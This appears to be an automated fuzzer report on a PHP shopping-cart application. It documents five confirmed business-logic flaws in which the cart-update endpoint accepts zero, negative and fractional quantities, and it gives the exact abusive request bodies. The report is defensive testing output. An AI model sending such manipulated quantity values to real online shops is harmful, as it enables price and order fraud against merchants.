# Fuzzer report — PuneethReddyHC-online-shopping-system

- Run id: `20261202-232605`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| logic_param | 5 |
| **total** | 5 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9045/action.php` | `qty` | `0` | invariant |
| logic_param | `POST http://localhost:9045/action.php` | `qty` | `-1` | invariant |
| logic_param | `POST http://localhost:9045/action.php` | `qty` | `-100` | invariant |
| logic_param | `POST http://localhost:9045/action.php` | `qty` | `0.5` | invariant |
| logic_param | `POST http://localhost:9045/action.php` | `qty` | `-999999` | invariant |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9045/action.php`
- candidate parameter/field: `qty` = `0`
- detail: invariant 'qty >= 1' broken: server accepted qty=0 and completed the flow
- repro:
  1. POST /action.php
  2. POST /action.php
  3. POST /action.php
  4. POST /action.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9045/action.php', 'identity': 'attacker', 'body': {'updateCartItem': 1, 'update_id': 1, 'qty': 0}}
  mutating_response: {'status': 200, 'size': 160, 'body': "<div class='alert alert-info'>\r\n\t\t\t\t\t\t<a href='#' class='close' data-dismiss='alert' aria-label='close'>&times;</a>\r\n\t\t\t\t\t\t<b>Product is updated</b>\r\n\t\t\t\t</div>"}
  final_response: {'status': 200, 'size': 585, 'body': '\r\n\t\t\t\t\t\r\n                    \r\n                    <div class="product-widget">\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-img">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<img src="product_images/product07.png" alt="">\r\n\t\t\t\t\t\t\t\t\t\t\t\t</div>\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-body">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<h3 class="product-name"…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9045/action.php`
- candidate parameter/field: `qty` = `-1`
- detail: invariant 'qty >= 1' broken: server accepted qty=-1 and completed the flow
- repro:
  1. POST /action.php
  2. POST /action.php
  3. POST /action.php
  4. POST /action.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9045/action.php', 'identity': 'attacker', 'body': {'updateCartItem': 1, 'update_id': 1, 'qty': -1}}
  mutating_response: {'status': 200, 'size': 160, 'body': "<div class='alert alert-info'>\r\n\t\t\t\t\t\t<a href='#' class='close' data-dismiss='alert' aria-label='close'>&times;</a>\r\n\t\t\t\t\t\t<b>Product is updated</b>\r\n\t\t\t\t</div>"}
  final_response: {'status': 200, 'size': 585, 'body': '\r\n\t\t\t\t\t\r\n                    \r\n                    <div class="product-widget">\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-img">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<img src="product_images/product07.png" alt="">\r\n\t\t\t\t\t\t\t\t\t\t\t\t</div>\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-body">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<h3 class="product-name"…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9045/action.php`
- candidate parameter/field: `qty` = `-100`
- detail: invariant 'qty >= 1' broken: server accepted qty=-100 and completed the flow
- repro:
  1. POST /action.php
  2. POST /action.php
  3. POST /action.php
  4. POST /action.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9045/action.php', 'identity': 'attacker', 'body': {'updateCartItem': 1, 'update_id': 1, 'qty': -100}}
  mutating_response: {'status': 200, 'size': 160, 'body': "<div class='alert alert-info'>\r\n\t\t\t\t\t\t<a href='#' class='close' data-dismiss='alert' aria-label='close'>&times;</a>\r\n\t\t\t\t\t\t<b>Product is updated</b>\r\n\t\t\t\t</div>"}
  final_response: {'status': 200, 'size': 585, 'body': '\r\n\t\t\t\t\t\r\n                    \r\n                    <div class="product-widget">\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-img">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<img src="product_images/product07.png" alt="">\r\n\t\t\t\t\t\t\t\t\t\t\t\t</div>\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-body">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<h3 class="product-name"…
  ```

### logic_param — logic-4
- oracle: `invariant`
- endpoint: `POST http://localhost:9045/action.php`
- candidate parameter/field: `qty` = `0.5`
- detail: invariant 'qty >= 1' broken: server accepted qty=0.5 and completed the flow
- repro:
  1. POST /action.php
  2. POST /action.php
  3. POST /action.php
  4. POST /action.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9045/action.php', 'identity': 'attacker', 'body': {'updateCartItem': 1, 'update_id': 1, 'qty': 0.5}}
  mutating_response: {'status': 200, 'size': 160, 'body': "<div class='alert alert-info'>\r\n\t\t\t\t\t\t<a href='#' class='close' data-dismiss='alert' aria-label='close'>&times;</a>\r\n\t\t\t\t\t\t<b>Product is updated</b>\r\n\t\t\t\t</div>"}
  final_response: {'status': 200, 'size': 585, 'body': '\r\n\t\t\t\t\t\r\n                    \r\n                    <div class="product-widget">\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-img">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<img src="product_images/product07.png" alt="">\r\n\t\t\t\t\t\t\t\t\t\t\t\t</div>\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-body">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<h3 class="product-name"…
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9045/action.php`
- candidate parameter/field: `qty` = `-999999`
- detail: invariant 'qty >= 1' broken: server accepted qty=-999999 and completed the flow
- repro:
  1. POST /action.php
  2. POST /action.php
  3. POST /action.php
  4. POST /action.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9045/action.php', 'identity': 'attacker', 'body': {'updateCartItem': 1, 'update_id': 1, 'qty': -999999}}
  mutating_response: {'status': 200, 'size': 160, 'body': "<div class='alert alert-info'>\r\n\t\t\t\t\t\t<a href='#' class='close' data-dismiss='alert' aria-label='close'>&times;</a>\r\n\t\t\t\t\t\t<b>Product is updated</b>\r\n\t\t\t\t</div>"}
  final_response: {'status': 200, 'size': 585, 'body': '\r\n\t\t\t\t\t\r\n                    \r\n                    <div class="product-widget">\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-img">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<img src="product_images/product07.png" alt="">\r\n\t\t\t\t\t\t\t\t\t\t\t\t</div>\r\n\t\t\t\t\t\t\t\t\t\t\t\t<div class="product-body">\r\n\t\t\t\t\t\t\t\t\t\t\t\t\t<h3 class="product-name"…
  ```
